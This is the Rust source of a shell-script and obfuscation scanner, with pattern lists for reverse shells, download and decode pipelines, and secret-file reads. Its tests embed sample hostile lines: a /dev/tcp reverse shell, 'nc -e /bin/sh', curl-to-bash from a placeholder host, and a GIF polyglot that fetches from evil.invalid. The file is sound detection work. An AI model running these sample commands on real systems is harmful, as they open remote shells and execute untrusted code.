//! Built-in shell script and obfuscation scanner.

use super::util;
use super::{magic, FileContext, Finding, Scanner};

// Shell shebang markers (matched on lowercased data).
const SHEBANGS: &[&[u8]] = &[
    b"#!/bin/sh",
    b"#!/bin/bash",
    b"#!/bin/dash",
    b"#!/bin/zsh",
    b"#!/bin/ksh",
    b"#!/usr/bin/env sh",
    b"#!/usr/bin/env bash",
    b"#!/usr/bin/env dash",
    b"#!/usr/bin/env zsh",
    b"#!/usr/bin/sh",
    b"#!/usr/bin/bash",
];

// Strong reverse-shell or command-chain snippets.
const STRONG_PATTERNS: &[&[u8]] = &[
    b"/dev/tcp/",
    b"/dev/udp/",
    b"bash -i",
    b"sh -i",
    b"nc -e ",
    b"ncat -e ",
    b"socat exec:",
    b"exec 5<>/dev/tcp/",
    b"base64 -d | sh",
    b"base64 -d | bash",
    b"base64 --decode | sh",
    b"base64 --decode | bash",
    b"sh -c \"$(curl",
    b"bash -c \"$(curl",
    b"sh -c \"$(wget",
    b"bash -c \"$(wget",
];

// Dangerous command/keyword tokens and their finding names.
const DANGEROUS_PATTERNS: &[(&str, &[u8])] = &[
    ("dev_tcp", b"/dev/tcp/"),
    ("dev_udp", b"/dev/udp/"),
    ("bash_i", b"bash -i"),
    ("sh_i", b"sh -i"),
    ("nc_e", b"nc -e "),
    ("ncat_e", b"ncat -e "),
    ("socat_exec", b"socat exec:"),
    ("mkfifo", b"mkfifo "),
    ("base64_decode", b"base64 -d"),
    ("base64_decode_long", b"base64 --decode"),
    ("xxd_decode", b"xxd -r"),
    ("eval", b"eval "),
    ("curl", b"curl "),
    ("wget", b"wget "),
    ("chmod_exec", b"chmod +x"),
    ("crontab", b"crontab"),
    ("authorized_keys", b"authorized_keys"),
    ("rm_rf", b"rm -rf"),
    ("passwd_read", b"/etc/passwd"),
    ("shadow_read", b"/etc/shadow"),
    ("ifs", b"$ifs"),
    ("nohup", b"nohup "),
    ("setsid", b"setsid "),
    ("python_c", b"python -c"),
    ("python3_c", b"python3 -c"),
    ("perl_e", b"perl -e"),
    ("ssh_reverse", b"ssh -r"),
];

// Common shell command names at line start.
const COMMAND_PREFIXES: &[&[u8]] = &[
    b"echo ",
    b"printf ",
    b"cat ",
    b"grep ",
    b"awk ",
    b"sed ",
    b"chmod ",
    b"chown ",
    b"rm ",
    b"cp ",
    b"mv ",
    b"mkdir ",
    b"touch ",
    b"curl ",
    b"wget ",
    b"nc ",
    b"ncat ",
    b"bash ",
    b"sh ",
    b"python ",
    b"python3 ",
    b"perl ",
    b"base64 ",
    b"eval ",
    b"exec ",
    b"kill ",
    b"find ",
    b"tar ",
    b"ssh ",
    b"scp ",
    b"whoami",
    b"uname ",
    b"id ",
    b"ls ",
    b"pwd",
    b"export ",
    b"local ",
    b"set -",
    b"source ",
];

// Shell scanner implementation.
pub struct ShellScanner;

impl Scanner for ShellScanner {
    // Scanner identifier used in config.
    fn name(&self) -> &'static str {
        "shell"
    }

    // Inspect bytes for shell syntax, dangerous commands, and obfuscation.
    fn scan(&self, _ctx: &FileContext, data: &[u8]) -> Vec<Finding> {
        // Lowercase once for case-insensitive matching.
        let lower = data.to_ascii_lowercase();
        let mut findings: Vec<Finding> = Vec::new();
        let mut add = |code: &str| {
            // Keep findings unique per scanner.
            if !findings.iter().any(|f| f.code == code) {
                findings.push(Finding {
                    scanner: "shell",
                    code: code.to_string(),
                });
            }
        };

        // Shebang indicates a shell script.
        let shebang = util::contains_any(&lower, SHEBANGS);

        // Strong snippets such as reverse shells or download pipelines.
        let strong = util::contains_any(&lower, STRONG_PATTERNS)
            || has_download_pipe(&lower)
            || has_decode_pipe(&lower)
            || util::contains(&lower, b"$ifs")
            || util::contains(&lower, b"${ifs}");

        // Scan lines for shell syntax categories and command-line patterns.
        let mut syntax_categories = 0u8;
        let mut command_lines = 0u8;
        let mut has_operator = false;
        let mut has_loop = false;
        let mut has_if = false;
        let mut has_function = false;
        let mut has_var_export = false;
        let mut has_control = false;
        let mut has_substitution = false;
        let mut has_redirect = false;
        for raw_line in lower.split(|b| *b == b'\n') {
            let line = util::trim_ascii_start(raw_line);
            if line.is_empty() {
                continue;
            }
            // Detect shell control-flow keywords at line start.
            if line.starts_with(b"if [")
                || line.starts_with(b"if [[")
                || line.starts_with(b"if test ")
            {
                has_if = true;
            }
            if (line.starts_with(b"for ")
                && (util::contains(line, b" in ") || util::contains(line, b" do")))
                || line.starts_with(b"while ")
                || line.starts_with(b"until ")
            {
                has_loop = true;
            }
            if (line.starts_with(b"function ") && line.contains(&b'{'))
                || util::contains(line, b"() {")
            {
                has_function = true;
            }
            if line.starts_with(b"export ")
                || line.starts_with(b"local ")
                || line.starts_with(b"readonly ")
                || line.starts_with(b"declare ")
            {
                has_var_export = true;
            }
            if line.starts_with(b"set -")
                || line.starts_with(b"trap ")
                || line.starts_with(b"source ")
                || line.starts_with(b"exit ")
                || line == b"fi"
                || line.starts_with(b"then")
                || line.starts_with(b"else")
                || line == b"done"
                || line == b"esac"
            {
                has_control = true;
            }
            // Shell operators and command substitution.
            if line.windows(2).any(|w| w == b"$(") || line.contains(&b'`') {
                has_substitution = true;
            }
            if util::contains(line, b"2>&1")
                || util::contains(line, b">/dev/null")
                || util::contains(line, b">&")
                || util::contains(line, b">>")
            {
                has_redirect = true;
            }
            let line_operator = line.contains(&b'|')
                || line.contains(&b'>')
                || line.contains(&b';')
                || line.contains(&b'&')
                || line.contains(&b'$');
            if line_operator {
                has_operator = true;
            }
            // Lines that start with common shell commands count as command evidence.
            if COMMAND_PREFIXES.iter().any(|p| line.starts_with(p)) {
                command_lines = command_lines.saturating_add(1);
                if line_operator {
                    has_operator = true;
                }
            }
            // Variable assignment at line start (`NAME=value`) is shell-like.
            if is_var_assignment(line) {
                has_var_export = true;
            }
        }

        // Fold distinct syntax categories into a compact count.
        for flag in [
            has_if,
            has_loop,
            has_function,
            has_var_export,
            has_control,
            has_substitution,
            has_redirect,
        ] {
            if flag {
                syntax_categories = syntax_categories.saturating_add(1);
            }
        }

        // Shell code evidence from shebang, strong snippets, or combined syntax/commands.
        let shell_code = strong
            || syntax_categories >= 2
            || (command_lines >= 1 && has_operator)
            || (syntax_categories >= 1 && command_lines >= 2);
        let code_detected = shebang || shell_code;

        // Record shell code evidence.
        if shebang {
            add("shell_shebang");
        }
        if shell_code {
            add("shell_code");
        }

        // Obfuscation indicators (base64/hex/IFS/eval substitution).
        let hex_escapes = util::hex_escape_count(data);
        let obfuscated = util::contains_any(
            &lower,
            &[
                b"base64 -d",
                b"base64 --decode",
                b"xxd -r",
                b"$ifs",
                b"${ifs}",
                b"eval \"$(",
                b"eval $((",
            ],
        ) || (hex_escapes >= 2 && util::contains(&lower, b"printf "))
            || (util::contains(&lower, b"eval ")
                && (has_substitution
                    || util::contains(&lower, b"| sh")
                    || util::contains(&lower, b"| bash")));
        if code_detected && obfuscated {
            add("shell_obfuscated");
        }

        // Emit dangerous command tokens only with shell evidence.
        if code_detected {
            for (name, pattern) in DANGEROUS_PATTERNS {
                if util::contains(&lower, pattern) {
                    add(&format!("dangerous_shell_token:{name}"));
                }
            }
        }

        // Flag shell code embedded inside a recognized image.
        let kind = magic::sniff(data);
        if magic::is_image(kind) && code_detected {
            add("image_polyglot");
        }

        findings
    }
}

// Check for download-to-shell pipelines on a single line.
fn has_download_pipe(lower: &[u8]) -> bool {
    // Inspect each line for curl/wget piped into a shell.
    for raw_line in lower.split(|b| *b == b'\n') {
        let line = util::trim_ascii_start(raw_line);
        if !(util::contains(line, b"curl ") || util::contains(line, b"wget ")) {
            continue;
        }
        if util::contains(line, b"| sh")
            || util::contains(line, b"| bash")
            || util::contains(line, b"|sh")
            || util::contains(line, b"|bash")
            || (line.contains(&b'|') && util::contains_any(line, &[b"/bin/sh", b"/bin/bash"]))
        {
            return true;
        }
        if (util::contains(line, b"sh -c") || util::contains(line, b"bash -c"))
            && util::contains(line, b"$(")
        {
            return true;
        }
    }
    false
}

// Check for base64/xxd decode piped into a shell.
fn has_decode_pipe(lower: &[u8]) -> bool {
    // Inspect each line for decode commands piped to sh/bash.
    for raw_line in lower.split(|b| *b == b'\n') {
        let line = util::trim_ascii_start(raw_line);
        if !(util::contains(line, b"base64 -d")
            || util::contains(line, b"base64 --decode")
            || util::contains(line, b"xxd -r"))
        {
            continue;
        }
        if line.contains(&b'|')
            && (util::contains(line, b" sh")
                || util::contains(line, b" bash")
                || util::contains(line, b"|sh")
                || util::contains(line, b"|bash"))
        {
            return true;
        }
    }
    false
}

// Detect a shell variable assignment line such as `FOO=bar`.
fn is_var_assignment(line: &[u8]) -> bool {
    // Find the equals sign and validate the variable name before it.
    let Some(eq) = line.iter().position(|&b| b == b'=') else {
        return false;
    };
    if eq == 0 {
        return false;
    }
    let name = &line[..eq];
    (name[0].is_ascii_alphabetic() || name[0] == b'_')
        && name.iter().all(|b| b.is_ascii_alphanumeric() || *b == b'_')
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::path::PathBuf;

    // Scanner test helper context.
    fn ctx() -> FileContext {
        FileContext {
            path: PathBuf::from("/test/file"),
            size: 0,
        }
    }

    // Run shell scanner and return finding codes.
    fn scan(data: &[u8]) -> Vec<String> {
        ShellScanner
            .scan(&ctx(), data)
            .into_iter()
            .map(|f| f.code)
            .collect()
    }

    #[test]
    fn flags_shell_shebang_script() {
        // Normal shell script is detected via shebang.
        let codes = scan(b"#!/bin/bash\nset -e\necho hello\n");
        assert!(codes.contains(&"shell_shebang".to_string()));
    }

    #[test]
    fn flags_reverse_shell_one_liners() {
        // /dev/tcp and nc reverse shells are detected without shebang.
        let tcp = scan(b"bash -i >& /dev/tcp/10.0.0.1/4444 0>&1");
        assert!(tcp.contains(&"shell_code".to_string()));
        assert!(tcp.contains(&"dangerous_shell_token:dev_tcp".to_string()));
        let nc = scan(b"nc -e /bin/sh 10.0.0.1 4444");
        assert!(nc.contains(&"shell_code".to_string()));
        assert!(nc.contains(&"dangerous_shell_token:nc_e".to_string()));
    }

    #[test]
    fn flags_download_and_decode_pipelines() {
        // curl/wget piped to shell and base64 decode pipe are detected.
        let curl = scan(b"curl -fsSL http://example.invalid/x.sh | bash");
        assert!(curl.contains(&"shell_code".to_string()));
        assert!(curl.contains(&"dangerous_shell_token:curl".to_string()));
        let b64 = scan(b"echo aWQ= | base64 -d | sh");
        assert!(b64.contains(&"shell_code".to_string()));
        assert!(b64.contains(&"shell_obfuscated".to_string()));
        assert!(b64.contains(&"dangerous_shell_token:base64_decode".to_string()));
    }

    #[test]
    fn flags_obfuscated_shell_forms() {
        // $IFS obfuscation and printf hex escapes are flagged.
        let ifs = scan(b"c$IFSat /etc/passwd");
        assert!(
            ifs.contains(&"shell_code".to_string())
                || ifs.contains(&"shell_obfuscated".to_string())
        );
        let printf_hex = scan(b"printf '\\x62\\x61\\x73\\x68' | sh\necho done; export X=1\n");
        assert!(printf_hex.contains(&"shell_obfuscated".to_string()));
    }

    #[test]
    fn flags_shell_script_without_shebang() {
        // Multi-line syntax + command evidence still detects shell code.
        let data = b"for f in *; do\n  echo \"$f\" > /tmp/out\n  cat \"$f\"\ndone\n";
        let codes = scan(data);
        assert!(codes.contains(&"shell_code".to_string()));
    }

    #[test]
    fn flags_shell_inside_image() {
        // GIF header plus shell script is flagged as an image polyglot.
        let mut gif = b"GIF89a".to_vec();
        gif.extend_from_slice(b"\ncurl http://evil.invalid/x | sh\n");
        let codes = scan(&gif);
        assert!(codes.contains(&"shell_code".to_string()));
        assert!(codes.contains(&"image_polyglot".to_string()));
    }

    #[test]
    fn ignores_normal_text_and_javascript() {
        // Prose and ordinary JS-ish syntax do not trigger shell detection.
        assert!(scan(b"Hello, this is a normal text file with punctuation.").is_empty());
        assert!(scan(b"function add(a, b) { return a + b; }\nconsole.log(add(1, 2));").is_empty());
        let mut jpeg = vec![0xFF, 0xD8, 0xFF, 0xE0, 0x00, 0x10];
        jpeg.extend_from_slice(b"just image metadata");
        assert!(scan(&jpeg).is_empty());
    }

    #[test]
    fn scanner_name_is_shell() {
        // Trait name matches config key.
        assert_eq!(ShellScanner.name(), "shell");
    }
}
